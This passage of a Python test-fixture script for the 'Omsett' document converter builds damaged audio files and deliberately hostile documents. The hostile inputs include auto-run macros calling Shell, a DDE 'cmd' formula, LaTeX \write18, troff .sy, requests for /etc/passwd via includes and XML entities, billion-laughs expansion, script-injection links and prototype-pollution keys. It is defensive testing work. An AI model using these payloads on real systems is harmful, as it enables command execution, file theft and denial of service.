      "flac", node="succeeds", group="unusual")
sound("low-bits-left-out.flac", F.flac([(left & ~0xFF, right & ~0xFF) for left, right in S.PAIRS], make=lambda column, depth: F.plain(column, depth, spare=8)),
      "Sound whose numbers all end in eight zeros, which the file leaves out and counts instead. They are put back.",
      "flac", node="succeeds", group="unusual")
sound("ten-minutes-of-silence.flac", b"fLaC" + F.part(0, F.label(S.RATE, 1, 16, 65535 * 101, F.checksum(QUIET * 101, 16), block=65535), last=True) + b"".join(F.stretch(i, 65535, [F.constant(0, 16)], 16) for i in range(101)),
      "Ten minutes of silence in fifteen hundred bytes. A small file that unpacks to a large one is not a lie when it says so: the label gives the length, it is within what a browser can hold, and it unpacks.",
      "flac", node="succeeds", group="unusual")
sound("length-not-given.flac", F.flac(S.PAIRS, total=0, md5=b"\0" * 16),
      "A FLAC sent as it was made, by a program that could not go back to fill in how much sound there was or the checksum of it. It is unpacked to its end.",
      "flac", node="succeeds", group="unusual")
sound("tags-in-front.flac", b"ID3\x03\0\0\0\0\0\x0c" + b"TIT2" + b"\0" * 8 + FLAC,
      "A FLAC with a block of an MP3's tags in front of it, as some programs write. The block says how long it is, and the FLAC is found after it.",
      "flac", node="succeeds", group="unusual")
sound("comments-run-past-their-end.flac", F.flac(S.PAIRS, extra=F.part(4, struct.pack("<I", 4) + b"test" + struct.pack("<II", 0xFFFFFFFF, 0x7FFFFFFF) + b"TITLE=x", last=True)),
      "A sound FLAC with four billion comments, the first of them two gigabytes long, in a part of twenty-three bytes. The comments are not followed past their end, and the sound converts.",
      "flac", node="succeeds", group="unusual")
sound("packed-sound-named-as-wav.wav", FLAC,
      "A FLAC with a WAV's name.",
      "flac", node="succeeds", mismatch=True, group="identity")

# MP3 says very little about itself: no length, no checksum, only a row of stretches that each
# say how long they are. A decoder plays whatever it can find, so a file with half its sound
# missing, or rubbish in the middle, plays as if nothing were wrong. Omsett walks the row first.
MP3 = read("mp3", "sample.mp3")
EVEN = read("mp3", "even-speed.mp3")
MP3_DAMAGED = "This MP3 is damaged: part-way through, it stops being MP3"


def stretches_of(data: bytes):
    """Where each stretch of an MP3 starts, by following the length each one gives."""
    at = 0
    if data[:3] == b"ID3":
        at = 10 + ((data[6] & 0x7F) << 21 | (data[7] & 0x7F) << 14 | (data[8] & 0x7F) << 7 | (data[9] & 0x7F))
    while data[at] == 0:
        at += 1
    found = []
    while at + 4 <= len(data) and data[at] == 0xFF and data[at + 1] & 0xE0 == 0xE0:
        first = (data[at + 1] >> 3) & 3 == 3
        kbps = ([0, 32, 40, 48, 56, 64, 80, 96, 112, 128, 160, 192, 224, 256, 320] if first else [0, 8, 16, 24, 32, 40, 48, 56, 64, 80, 96, 112, 128, 144, 160])[data[at + 2] >> 4]
        rate = {3: [44100, 48000, 32000], 2: [22050, 24000, 16000], 0: [11025, 12000, 8000]}[(data[at + 1] >> 3) & 3][(data[at + 2] >> 2) & 3]
        size = (144000 if first else 72000) * kbps // rate + ((data[at + 2] >> 1) & 1)
        found.append((at, size))
        at += size
    return found


EVEN_AT = stretches_of(EVEN)
MP3_AT = stretches_of(MP3)
tagged = lambda body: b"ID3\x03\0\0" + bytes([(len(body) >> 21) & 0x7F, (len(body) >> 14) & 0x7F, (len(body) >> 7) & 0x7F, len(body) & 0x7F]) + body
words_of = lambda name, text: name + struct.pack(">IH", len(text) + 1, 0) + b"\0" + text

sound("truncated.mp3", MP3[: len(MP3) // 2],
      "An MP3 cut off half-way. Its first stretch counts the stretches that should follow, and they are not all there. A player would play the half without a word.",
      "mp3", node="fails", note=CUT % "MP3")
sound("stops-inside-a-stretch.mp3", EVEN[: EVEN_AT[6][0] + 100],
      "An MP3 with no count of its stretches, which stops a hundred bytes into one. Each stretch says how long it is, and this one is not.",
      "mp3", node="fails", note=CUT % "MP3")
sound("rubbish-in-the-middle.mp3", EVEN[: EVEN_AT[4][0]] + bytes(random.Random(7).randrange(1, 255) for _ in range(900)) + EVEN[EVEN_AT[6][0] :],
      "An MP3 with nine hundred bytes of rubbish where two of its stretches were. A player skips to the next stretch it can find, and nobody is told that sound is missing.",
      "mp3", node="fails", note=MP3_DAMAGED)
sound("says-a-million-stretches.mp3", patched(MP3, MP3.find(b"Xing") + 8, struct.pack(">I", 1_000_000)),
      "An MP3 whose first stretch says a million more follow, in a file of two thousand bytes.",
      "mp3", node="fails", note=CUT % "MP3")
sound("rate-changes-part-way.mp3", EVEN + read("mp3", "one-channel.mp3")[stretches_of(read("mp3", "one-channel.mp3"))[1][0] :],
      "Two MP3s end to end, the second at half the rate of the first and with one channel. Played as one, the second half would run at double speed.",
      "mp3", node="fails", note=MP3_DAMAGED)
sound("speed-not-stated.mp3", patched(EVEN, 2, bytes([EVEN[2] & 0x0F])),
      "An MP3 whose first stretch leaves out how fast it is packed, which the format allows and which means nothing says how long the stretch is.",
      "mp3", node="fails", note="This MP3 does not say how fast its sound is packed, which Omsett cannot read yet")
sound("tags-and-no-sound.mp3", tagged(words_of(b"TIT2", b"Nothing follows")) + b"\0" * 64,
      "A block of tags, of the kind an MP3 opens with, and no MP3 after it.",
      "unknown", group="identity")
sound("tags-longer-than-the-file.mp3", b"ID3\x03\0\0\x7f\x7f\x7f\x7f" + MP3[10:],
      "An MP3 whose block of tags says it is 256 megabytes long. The sound would be somewhere past the end of the file.",
      "mp3", node="fails", note=NOT_SOUND % "MP3")

sound("tags-at-the-end.mp3", EVEN + b"TAG" + b"Test pattern".ljust(30, b"\0") + b"Omsett".ljust(30, b"\0") + b"\0" * 65,
      "An MP3 with the older kind of tags, a hundred and twenty-eight bytes after the sound. They are not sound, and are not taken for damage.",
      "mp3", node="succeeds", group="unusual")
sound("even-speed-no-count.mp3", EVEN,
      "An MP3 with nothing in front of its sound: no tags and no count of its stretches. Its length is whatever the walk finds.",
      "mp3", node="succeeds", group="unusual")
sound("music-named-as-sound.wav", MP3,
      "An MP3 with a WAV's name.",
      "mp3", node="succeeds", mismatch=True, group="identity")
sound("an-older-layer.mp3", bytes([0xFF, 0xFD, 0x90, 0x04]) + b"\0" * 414 + bytes([0xFF, 0xFD, 0x90, 0x04]) + b"\0" * 414,
      "MPEG sound of the second layer, MP3's forerunner, with an MP3's name. It is a different format, and is not read as MP3.",
      "unregistered", group="identity")

G = "code"
LIST_OF_NOTES = S.info(INAM=CB, IART=CB, ICMT=CB, ISFT=MARK.encode())
BROADCAST = S.part(b"bext", (CB + b"\0" * 256)[:256] + (CB + b"\0" * 32)[:32] + b"\0" * 32 + b"2026-11-24" + b"\0" * 300)
code("code.doc", W.document([W.para(CANARY, style=1), W.para(CANARY, " ", W.link(CANARY, "javascript:" + MARK), " ", W.run(CANARY, W.BOLD)), *W.row(CANARY, "__proto__")], title=CB[:200], author=CB[:200], extra=[("_VBA_PROJECT", b"Sub AutoOpen(): Shell \"" + SHELL.encode() + b"\": End Sub")]),
     WHY % "as a heading, as text, as the words and the address of a link, in a table, as the title and the author, and beside a macro set to run on opening", "doc", node="succeeds")


def code_slide(deck):
    return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0)), P.shape(1026, placeholder=P.P_BODY, textbox=P.ref(1)),
             P.shape(1027, textbox=P.text(deck, P.OTHER, [P.para(CANARY)])),
             P.shape(1028, kind=75, props=[(0x4104, 1)], alt=CANARY),
             P.table(deck, 1029, [[CANARY, "__proto__"], ["constructor", CANARY]])],
            [P.text(deck, P.TITLE, [P.para(CANARY)]),
             P.text(deck, P.BODY, [P.para(CANARY, " ", P.run(CANARY, link="javascript:" + MARK), " ", P.run(CANARY, P.BOLD)), P.para(P.run(CANARY, link=CANARY), indent=1)])], False)


code("code.odt", O.document(O.h(XML_CANARY.decode(), 1) + O.p(XML_CANARY.decode() + " " + O.link(XML_CANARY.decode(), "javascript:" + MARK) + " " + O.span(XML_CANARY.decode(), "T1")) + O.table([[XML_CANARY.decode(), "__proto__"], ["constructor", XML_CANARY.decode()]]) + O.p(O.picture("Pictures/x.png", XML_CANARY.decode())),
                          title=XML_CANARY.decode(), author=XML_CANARY.decode(), pictures={"Pictures/x.png": CB}),
     WHY % "as a heading, as text, as the words and the address of a link, in a table, as a picture's description and as the picture itself, and as the title and the author", "odt", node="succeeds")
code("code.ods", S2.workbook(['<table:table table:name="%s">%s</table:table>' % (XML_CANARY.decode(), "".join([
        S2.row(S2.text("name"), S2.text("__proto__"), S2.text("constructor")),
        S2.row(S2.text(XML_CANARY.decode()), '<table:table-cell table:formula="of:=WEBSERVICE(&quot;http://canary.invalid/x&quot;)" office:value-type="string" office:string-value="%s"><text:p>%s</text:p></table:table-cell>' % (XML_CANARY.decode(), XML_CANARY.decode()), S2.text("polluted")),
    ]))], extra={"Basic/Standard/Module1.xml": b'<script:module script:name="Module1">Sub Main: Shell("' + SHELL.encode() + b'"): End Sub</script:module>'}),
     WHY % "in cells, as the name of a sheet, in a formula that asks another site for a page, beside column names meant to reach every object, and beside a macro", "ods", node="succeeds")
code("code.odp", P2.presentation([P2.page("One", [P2.box(O.p(XML_CANARY.decode()), "title"), P2.box(O.p(XML_CANARY.decode() + " " + O.link(XML_CANARY.decode(), "javascript:" + MARK)), "outline"),
                                                    '<draw:frame><draw:image xlink:href="Pictures/x.png"/><svg:desc>%s</svg:desc></draw:frame>' % XML_CANARY.decode(),
                                                    '<draw:frame>%s</draw:frame>' % O.table([[XML_CANARY.decode(), "__proto__"], ["constructor", XML_CANARY.decode()]])],
                                  notes=XML_CANARY.decode())], title=XML_CANARY.decode(), author=XML_CANARY.decode(), pictures={"Pictures/x.png": CB}),
     WHY % "as a slide's title, in its outline, as the words and the address of a link, as a picture's description and as the picture itself, in a table, as speaker notes, and as the title and the author", "odp", node="succeeds")
code("code.rtf", RT.document(RT.heading(CANARY, 0) + RT.para(RT.letters(CANARY) + " " + '{\\field{\\*\\fldinst{HYPERLINK "javascript:' + MARK + '"}}{\\fldrslt ' + RT.letters(CANARY) + '}}') + RT.table([[CANARY, "__proto__"], ["constructor", CANARY]]),
                             title=CANARY, author=CANARY),
     WHY % "as a heading, as text, as the words and the address of a link, in a table, and as the title and the author", "rtf", node="succeeds")
code("code.txt", (CANARY + "\n\n" + CANARY + "\n").encode(),
     WHY % "as the words of a plain text file", "txt", node="succeeds")
for ext, codec in [("m4a", ["-c:a", "aac", "-b:a", "64k"]), ("ogg", ["-c:a", "vorbis", "-strict", "-2", "-ac", "2"]), ("opus", ["-c:a", "libopus"]), ("wv", ["-c:a", "wavpack"]), ("wma", ["-c:a", "wmav2"])]:
    code("code." + ext, ffmpeg_made(ext, "-i", SOUND_WAV, *codec, "-metadata", "title=" + CANARY, "-metadata", "artist=" + CANARY, "-metadata", "comment=" + CANARY),
         WHY % "as the title, the artist and a comment", ext, node="succeeds", absent="omsett_canary")
code("code.ppt", P.presentation([code_slide], title=CB[:200], author=CB[:200], notes_text=CANARY, pictures=[CB + b" " * 64], extra=[("_VBA_PROJECT", b"Sub Auto_Open(): Shell \"" + SHELL.encode() + b"\": End Sub")]),
     WHY % "as a title, in a list, in a box drawn by hand, as a picture's description and as the picture itself, in a table, as the words and the address of a link, as speaker notes, as the title and the author, and beside a macro set to run on opening", "ppt", node="succeeds")
code("code.xls", X.container([("Workbook", X.workbook([(CANARY[:28], X.text_cell(0, 0, 0) + X.text_cell(0, 1, 1) + X.text_cell(1, 0, 2) + X.text_cell(1, 1, 3) + X.rec(0x0204, X.cell(2, 0) + X.words(CANARY)) + X.formula(2, 1, "=cmd|' /C " + SHELL + "'!A0"))], ["name", "__proto__", CANARY, "polluted"])), ("\x05SummaryInformation", X.about(CB[:200], CB[:200], MARK.encode())), ("_VBA_PROJECT_CUR", b"Sub Auto_Open(): Shell \"" + SHELL.encode() + b"\": End Sub")], small=True),
     WHY % "in cells, as the name of a sheet, as the title and the author, in a formula that asks to run a command, and in a macro set to run on opening", "xls", node="succeeds")
BOOK_PAGE = '<h1 onclick="%s">%s</h1><p>%s <a href="javascript:%s">a link</a> <img src="http://canary.invalid/x.png" onerror="%s" alt="x"/></p><script>%s</script><iframe src="http://canary.invalid/"></iframe><form action="http://canary.invalid/"><input name="x"/></form>' % (MARK, "A title", "Text", MARK, MARK, MARK)
BOOK_STYLE = b'@import url("http://canary.invalid/a.css");\nbody { background: url(http://canary.invalid/b.png); width: expression(' + MARK.encode() + b') }\n@font-face { font-family: x; src: url(http://canary.invalid/f.woff) }\n'
code("code.azw3", K.newer(chapters=[("One", BOOK_PAGE), ("Two", "<p>" + CANARY.replace("&", "&amp;").replace("<", "&lt;") + "</p>")], style=BOOK_STYLE, title=CB[:120], author=CB[:120]),
     WHY % "as the title and the author, in a page as a script, a handler, a link that is code, a frame and a form, and in a stylesheet that asks another site for a picture and a font", "azw3", node="succeeds")
code("code.epub", E.book(pages=[("title.xhtml", CANARY.replace("&", "&amp;").replace("<", "&lt;"), BOOK_PAGE), ("two.xhtml", "Two", "<p>" + CANARY.replace("&", "&amp;").replace("<", "&lt;") + "</p>")], style=BOOK_STYLE.decode(), title=CB[:120].decode(), author=CB[:120].decode()),
     WHY % "as the title and the author, in the list of contents, in a page as a script, a handler, a link that is code, a frame and a form, and in a stylesheet that asks another site for a picture and a font", "epub", node="succeeds")
code("code.mobi", K.older(title=CB[:120], author=CB[:120], change=lambda parts: parts.update(text=("<html><body>" + BOOK_PAGE + "<mbp:pagebreak/><p>second page</p></body></html>").encode())),
     WHY % "as the title and the author, and in a page as a script, a handler, a link that is code, a frame and a form", "mobi", node="succeeds")
code("code.wav", S.wav(PCM, before=BROADCAST, after=LIST_OF_NOTES + S.part(b"id3 ", b"ID3\x03\0\0\0\0\0\x7fTIT2" + CB)),
     WHY % "as the title, the artist and the comment, in a broadcaster's description, and in a block of tags", "wav", node="succeeds", absent="omsett_canary")
code("code.w64", w64_of(S.wav(PCM, before=BROADCAST, after=LIST_OF_NOTES + S.part(b"id3 ", b"ID3\x03\0\0\0\0\0\x7fTIT2" + CB))),
     WHY % "as the title, the artist and the comment, in a broadcaster's description, and in a block of tags", "w64", node="succeeds", absent="omsett_canary")
code("code.aiff", S.aiff(PCM_BIG, before=b"".join(S.part(name, CB, little=False) for name in (b"NAME", b"AUTH", b"(c) ", b"ANNO")), after=S.part(b"ID3 ", b"ID3\x03\0\0\0\0\0\x7fTIT2" + CB, little=False)),
     WHY % "as the title, the artist, the copyright line and a comment, and in a block of tags", "aiff", node="succeeds", absent="omsett_canary")
code("code.flac", F.flac(S.PAIRS, extra=F.part(4, F.comments(vendor=MARK.encode(), TITLE=CB, ARTIST=CB, COMMENT=CB, ENCODER=CB)) + F.part(6, F.picture(CB, CB), last=True)),
     WHY % "as the title, the artist and a comment, as the name of the program that made the file, and as the description of its cover picture", "flac", node="succeeds", absent="omsett_canary")
code("code.mp3", tagged(b"".join(words_of(name, CB) for name in (b"TIT2", b"TPE1", b"TALB", b"TSSE")) + b"COMM" + struct.pack(">IH", len(CB) + 5, 0) + b"\0eng\0" + CB + b"APIC" + struct.pack(">IH", len(CB) + 14, 0) + b"\0image/png\0\x03" + CB + b"\0") + MP3[MP3_AT[0][0] :],
     WHY % "as the title, the artist, the album and a comment, as the name of the program that made the file, and as the description of its cover picture", "mp3", node="succeeds", absent="omsett_canary")
code("code.au", S.au(PCM_BIG, note=CB + b"\0"),
     WHY % "as the note an AU carries between its label and its sound", "au", node="succeeds", absent="omsett_canary")


# --- Writing in marks: reStructuredText, LaTeX, Org, AsciiDoc, wiki text, DocBook, notebooks ------
# All of these are text, read by Pandoc after Omsett's own check of the file. A document in
# one of them can ask for another file to be put into it, can carry a piece of a web page to be
# passed through as it is, and can be nested until the reader never comes back. A file that
# would make Pandoc hang is refused before Pandoc sees it; one that only asks for what it
# cannot have is converted without it.
G = "marks"
DEEP = "This file is nested too deeply to convert"
SEVERAL = "This %s document is made of several files (it includes others), and only this one was given. Omsett cannot put them together"
SHORTHAND = "This %s file declares shorthand of its own (<!ENTITY), which Omsett does not read"
XC = XML_CANARY.decode()
C = CANARY

trap("asks-for-another-file.rst", b"Minutes\n=======\n\nBefore.\n\n.. include:: /etc/passwd\n\n.. include:: ../../secrets.txt\n\nAfter.\n",
     "A reStructuredText document that asks for two other files to be put into it, one of them the computer's list of accounts. Pandoc is given no file but this one, so it finds neither; the rest is converted, and the result says that parts are missing.",
     "rst", node="succeeds", group=G, absent="root:")
trap("table-kept-in-another-file.rst", b"Figures\n=======\n\n.. csv-table::\n   :file: /etc/passwd\n",
     "A reStructuredText document whose table is kept in another file. There is no such file to read, and the document is refused in words that say why.",
     "rst", node="fails", note=SEVERAL % "reStructuredText", group=G)
trap("piece-of-a-page-with-a-script.rst", ("Title\n=====\n\n.. raw:: html\n\n   <script>%s</script><p onclick=\"%s\">Words that are kept.</p>\n\n`a link <javascript:%s>`_\n" % (MARK, MARK, MARK)).encode(),
     "A reStructuredText document that carries a piece of a web page to be passed through as it is, with a script in it, and a link that is code. The page is cleaned like any other.",
     "rst", node="succeeds", group=G, absent="<script")
trap("lists-two-hundred-deep.rst", "".join("%s- x\n\n" % ("  " * i) for i in range(200)).encode(),
     "A list inside a list, two hundred deep. Pandoc slows sharply with depth; this is refused before it starts.",
     "rst", node="fails", note=DEEP, group=G)
trap("includes-another-file.adoc", b"= Handbook\n\nBefore.\n\ninclude::chapters/one.adoc[]\n\nAfter.\n",
     "An AsciiDoc book kept as several files, of which only the first was dropped. It is refused in words that say so, not converted without its chapters.",
     "asciidoc", node="fails", note=SEVERAL % "AsciiDoc", group=G)
trap("command-defined-as-itself.tex", b"\\documentclass{article}\n\\newcommand{\\again}{x\\again}\n\\def\\more{\\more\\more}\n\\begin{document}\nBefore. \\again \\more After.\n\\end{document}\n",
     "A LaTeX document that defines two commands in terms of themselves and then uses them. Followed, they never end. Omsett works out that they do not before it follows any, and reads the document without them.",
     "latex", node="succeeds", group=G)
trap("command-that-doubles-what-it-is-given.tex", ("\\documentclass{article}\n\\newcommand{\\twice}[1]{#1#1}\n\\begin{document}\nBefore. " + "\\twice{" * 40 + "x" + "}" * 40 + " After.\n\\end{document}\n").encode(),
     "A LaTeX document with a command that writes what it is given twice, used inside itself forty times: a million million letters from a file of four hundred. Omsett works out the length before any of it is written.",
     "latex", node="succeeds", group=G)
trap("command-that-doubles-as-it-is-defined.tex", ("\\documentclass{article}\n\\def\\grow{x}\n" + "\\edef\\grow{\\grow\\grow}\n" * 40 + "\\begin{document}\nBefore. \\grow After.\n\\end{document}\n").encode(),
     "A LaTeX document that defines a command as two of itself, forty times over, each worked out as it is defined.",
     "latex", node="succeeds", group=G)
trap("commands-that-call-each-other.tex", b"\\documentclass{article}\n\\newcommand{\\ping}{a\\pong}\n\\newcommand{\\pong}{b\\ping}\n\\newenvironment{round}{\\begin{round}}{\\end{round}}\n\\begin{document}\nBefore. \\ping \\begin{round}x\\end{round} After.\n\\end{document}\n",
     "A LaTeX document with two commands each defined as the other, and a part that opens by opening itself.",
     "latex", node="succeeds", group=G)
trap("asks-to-run-a-command.tex", ("\\documentclass{article}\n\\begin{document}\nBefore.\n\\immediate\\write18{%s}\n\\input{|\"%s\"}\n\\input{/etc/passwd}\nAfter.\n\\end{document}\n" % (SHELL, SHELL)).encode(),
     "A LaTeX document that asks for a command to be run, twice, and for the computer's list of accounts to be put into it. LaTeX is read here, never run.",
     "latex", node="succeeds", group=G, absent="root:")
trap("environments-a-hundred-deep.tex", ("\\documentclass{article}\n\\begin{document}\n" + "\\begin{itemize}\\item x\n" * 100 + "\\end{itemize}\n" * 100 + "\\end{document}\n").encode(),
     "A LaTeX list inside a list, a hundred deep.",
     "latex", node="fails", note=DEEP, group=G)
trap("not-utf8.tex", "\\documentclass{article}\n\\begin{document}\nCaf\u00e9 au lait.\n\\end{document}\n".encode("cp1252"),
     "A LaTeX document in the encoding Windows once used. It is not UTF-8 text, so it is not taken for text at all.",
     "unknown", group="identity")
trap("picture-named-as-notes.org", GOOD,
     "A PNG with the name of an Org file. A name never makes text of something that is not.",
     "png", node="succeeds", mismatch=True, group="identity")
trap("lists-twelve-deep.twiki", "\n".join("%s* x" % ("   " * (i + 1)) for i in range(12)).encode() + b"\n",
     "A TWiki list twelve deep. Pandoc's reader doubles its work with every level of such a list, and sixteen never finish.",
     "twiki", node="fails", note=DEEP, group=G)
trap("tables-twelve-deep.mediawiki", ("{|\n|\n" * 12 + "x\n" + "|}\n" * 12).encode(),
     "A wiki table inside a table, twelve deep, which Pandoc's reader takes longer over with every level.",
     "mediawiki", node="fails", note=DEEP, group=G)
trap("quotations-twelve-deep.t2t", ("Title\n\n\n" + "\n".join("%sx" % ("\t" * (i + 1)) for i in range(12)) + "\n").encode(),
     "A txt2tags quotation inside a quotation, twelve deep, which Pandoc's reader takes longer over with every level.",
     "t2t", node="fails", note=DEEP, group=G)
LAUGHS = '<?xml version="1.0"?>\n<!DOCTYPE article [\n<!ENTITY a "ha ha ha ha ha ha ha ha ha ha ">\n' + "".join('<!ENTITY %s "%s">\n' % (chr(98 + i), ("&%s;" % chr(97 + i)) * 10) for i in range(8)) + ']>\n<article xmlns="http://docbook.org/ns/docbook" version="5.0"><title>T</title><para>&i;</para></article>\n'
trap("shorthand-that-grows.dbk", LAUGHS.encode(),
     "A DocBook file that declares shorthand for a few words, and shorthand for ten of those, eight times over: a billion words from a kilobyte. A file that declares shorthand of its own is not read.",
     "docbook", node="fails", note=SHORTHAND % "DocBook", group=G)
trap("shorthand-for-another-file.jats", b'<?xml version="1.0"?>\n<!DOCTYPE article PUBLIC "-//NLM//DTD JATS (Z39.96) Journal Archiving and Interchange DTD v1.2 20190208//EN" "JATS-archivearticle1.dtd" [\n<!ENTITY secrets SYSTEM "file:///etc/passwd">\n]>\n<article dtd-version="1.2"><body><p>&secrets;</p></body></article>\n',
     "A journal article that declares shorthand for a file on the computer, and uses it in a paragraph.",
     "jats", node="fails", note=SHORTHAND % "JATS", group=G)
trap("outline-a-hundred-deep.opml", ('<?xml version="1.0"?>\n<opml version="2.0"><head><title>T</title></head><body>' + '<outline text="t">' * 100 + "</outline>" * 100 + "</body></opml>\n").encode(),
     "An outline whose entries are each inside the one before, a hundred deep.",
     "opml", node="fails", note=DEEP, group=G)
trap("notebook-that-shows-a-script.ipynb", json.dumps({"cells": [{"cell_type": "markdown", "metadata": {}, "source": ["# Results\n", "\n", "<script>%s</script> [a link](javascript:%s)" % (MARK, MARK)]}, {"cell_type": "code", "execution_count": 1, "metadata": {}, "source": ["display(HTML(page))"], "outputs": [{"output_type": "display_data", "metadata": {}, "data": {"text/html": ["<script>%s</script><b>Shown</b>" % MARK], "application/javascript": [MARK], "image/png": "bm90IGEgcGljdHVyZQ=="}}]}], "metadata": {}, "nbformat": 4, "nbformat_minor": 5}).encode(),
     "A notebook whose text holds a script, and whose code left behind a piece of a web page with a script in it, a script on its own, and a picture that is not a picture. Nothing in a notebook is run, and what it shows is cleaned.",
     "ipynb", node="succeeds", group=G, absent="<script")
trap("notebook-from-before-version-4.ipynb", b'{"metadata": {"name": "old"}, "nbformat": 3, "nbformat_minor": 0, "worksheets": [{"cells": [{"cell_type": "markdown", "source": ["Words."]}]}]}\n',
     "A notebook in the form used before 2014, which keeps its cells in worksheets. It is refused in words that say what to do.",
     "ipynb", node="fails", note="This notebook is in an older form of the format (before version 4). Open it in Jupyter and save it again", group=G)
trap("data-named-as-a-notebook.ipynb", b'{"name": "Ada", "cells": 3}\n',
     "JSON that is not a notebook, with a notebook's name.",
     "ipynb", node="fails", note="This file is not a valid Jupyter notebook", group=G)
trap("manual-that-asks-for-another.man", (".TH TOOL 1\n.SH NAME\ntool \\- does a thing\n.so /etc/passwd\n.sy %s\n.pso %s\n.SH SEE ALSO\nother(1)\n" % (SHELL, SHELL)).encode(),
     "A manual page that asks for another file to be put into it, and for a command to be run, twice.",
     "man", node="succeeds", group=G, absent="root:")

G = "code"
TABLE = "| %s | __proto__ |\n" % C
QUOTES = "'" * 3
MARKS_CODE = {
    "rst": ("code.rst", "%s\n%s\n\n%s\n\n`a link <javascript:%s>`_\n\n.. raw:: html\n\n   <script>%s</script>\n\n.. image:: javascript:%s\n\n::\n\n   %s\n" % (C, "=" * len(C), C, MARK, MARK, MARK, C)),
    "latex": ("code.tex", "\\documentclass{article}\n\\title{Title}\n\\author{%s}\n\\begin{document}\n\\maketitle\n\\section{Heading}\n\n\\begin{verbatim}\n%s\n\\end{verbatim}\n\n\\href{javascript:%s}{a link} \\url{javascript:%s}\n\\immediate\\write18{%s}\n\\input{|\"%s\"}\n\\includegraphics{javascript:%s}\n\\end{document}\n" % (MARK, C, MARK, MARK, SHELL, SHELL, MARK)),
    "org": ("code.org", "#+TITLE: %s\n#+AUTHOR: %s\n\n* %s\n\n%s\n\n[[javascript:%s][a link]]\n\n#+BEGIN_EXPORT html\n<script>%s</script>\n#+END_EXPORT\n\n#+BEGIN_SRC sh :exports results\n%s\n#+END_SRC\n\n#+INCLUDE: \"/etc/passwd\"\n\n%s" % (C, C, C, C, MARK, MARK, SHELL, TABLE)),
    "asciidoc": ("code.adoc", "= Title\n\n== %s\n\n%s\n\nlink:javascript:%s[a link]\n\n++++\n<script>%s</script>\n++++\n\n|===\n|%s |__proto__\n|===\n" % (C, C, MARK, MARK, C)),
    "mediawiki": ("code.mediawiki", "= %s =\n\n%s\n\n[javascript:%s a link]\n\n<script>%s</script>\n\n{{#invoke:x|%s}}\n\n{|\n| %s\n| __proto__\n|}\n" % (C, C, MARK, MARK, SHELL, C)),
    "textile": ("code.textile", "h1. %s\n\n%s\n\n\"a link\":javascript:%s\n\n<script>%s</script>\n\n|%s|__proto__|\n" % (C, C, MARK, MARK, C)),
    "djot": ("code.dj", "# %s\n\n%s\n\n[a link](javascript:%s)\n\n```=html\n<script>%s</script>\n```\n\n%s" % (C, C, MARK, MARK, TABLE)),
    "dokuwiki": ("code.dokuwiki", "====== %s ======\n\n%s\n\n[[javascript:%s|a link]]\n\n<html><script>%s</script></html>\n\n<php>system('%s');</php>\n\n%s" % (C, C, MARK, MARK, SHELL, TABLE)),
    "jira": ("code.jira", "h1. %s\n\n%s\n\n[a link|javascript:%s]\n\n{html}<script>%s</script>{html}\n\n|%s|__proto__|\n" % (C, C, MARK, MARK, C)),
    "muse": ("code.muse", "#title %s\n#author %s\n\n* %s\n\n%s\n\n[[javascript:%s][a link]]\n\n<literal style=\"html\"><script>%s</script></literal>\n\n<lisp>(shell-command \"%s\")</lisp>\n" % (C, C, C, C, MARK, MARK, SHELL)),
    "man": ("code.man", ".TH \"Title\" 1\n.SH NAME\n%s\n.PP\n.UR javascript:%s\na link\n.UE\n.sy %s\n.pso %s\n.so /etc/passwd\n.PP\n%s\n" % (C, MARK, SHELL, SHELL, C)),
    "docbook": ("code.dbk", '<?xml version="1.0"?>\n<article xmlns="http://docbook.org/ns/docbook" xmlns:xlink="http://www.w3.org/1999/xlink" version="5.0"><info><title>%s</title><author><personname>%s</personname></author></info><section><title>%s</title><para>%s <link xlink:href="javascript:%s">a link</link></para><?php system("%s"); ?><informaltable><tgroup cols="2"><tbody><row><entry>%s</entry><entry>__proto__</entry></row></tbody></tgroup></informaltable></section></article>\n' % (XC, XC, XC, XC, MARK, SHELL, XC)),
    "jats": ("code.jats", '<?xml version="1.0"?>\n<!DOCTYPE article PUBLIC "-//NLM//DTD JATS (Z39.96) Journal Archiving and Interchange DTD v1.2 20190208//EN" "JATS-archivearticle1.dtd">\n<article xmlns:xlink="http://www.w3.org/1999/xlink" dtd-version="1.2"><front><article-meta><title-group><article-title>%s</article-title></title-group><contrib-group><contrib contrib-type="author"><name><surname>%s</surname></name></contrib></contrib-group></article-meta></front><body><sec><title>%s</title><p>%s <ext-link ext-link-type="uri" xlink:href="javascript:%s">a link</ext-link></p><table-wrap><table><tbody><tr><td>%s</td><td>__proto__</td></tr></tbody></table></table-wrap></sec></body></article>\n' % (XC, XC, XC, XC, MARK, XC)),
    "opml": ("code.opml", '<?xml version="1.0"?>\n<opml version="2.0"><head><title>%s</title><ownerName>%s</ownerName></head><body><outline text="%s" _note="%s &lt;script&gt;%s&lt;/script&gt; [a link](javascript:%s)"><outline text="__proto__"/></outline></body></opml>\n' % (XC, XC, XC, XC, MARK, MARK)),
    "ipynb": ("code.ipynb", json.dumps({"__proto__": {"polluted": True}, "cells": [{"cell_type": "markdown", "metadata": {"__proto__": {"polluted": True}}, "source": ["# %s\n" % C, "\n", C, "\n\n[a link](javascript:%s)\n\n<script>%s</script>" % (MARK, MARK)]}, {"cell_type": "code", "execution_count": 1, "metadata": {}, "source": ["import os; os.system(%s)" % json.dumps(SHELL)], "outputs": [{"output_type": "display_data", "metadata": {}, "data": {"text/html": ["<script>%s</script>" % MARK, C], "application/javascript": [MARK], "text/plain": [C]}}]}], "metadata": {"title": C, "authors": [{"name": C}]}, "nbformat": 4, "nbformat_minor": 5})),
    "creole": ("code.creole", "= %s =\n\n%s\n\n[[javascript:%s|a link]]\n\n{{{\n%s\n}}}\n\n|%s|__proto__|\n" % (C, C, MARK, C, C)),
    "t2t": ("code.t2t", "Title\n%s\n\n\n= %s =\n\n%s\n\n[a link javascript:%s]\n\n%s\n<script>%s</script>\n%s\n\n%%!includeconf: /etc/passwd\n%%!postproc: x %s\n\n%s" % (MARK, C, C, MARK, QUOTES, MARK, QUOTES, SHELL, TABLE)),
    "twiki": ("code.twiki", "---+ %s\n\n%s\n\n[[javascript:%s][a link]]\n\n<script>%s</script>\n\n%%INCLUDE{\"/etc/passwd\"}%%\n\n%s" % (C, C, MARK, MARK, TABLE)),
    "tikiwiki": ("code.tiki", "! %s\n\n%s\n\n[javascript:%s|a link]\n\n{HTML()}<script>%s</script>{HTML}\n\n||%s|__proto__||\n" % (C, C, MARK, MARK, C)),
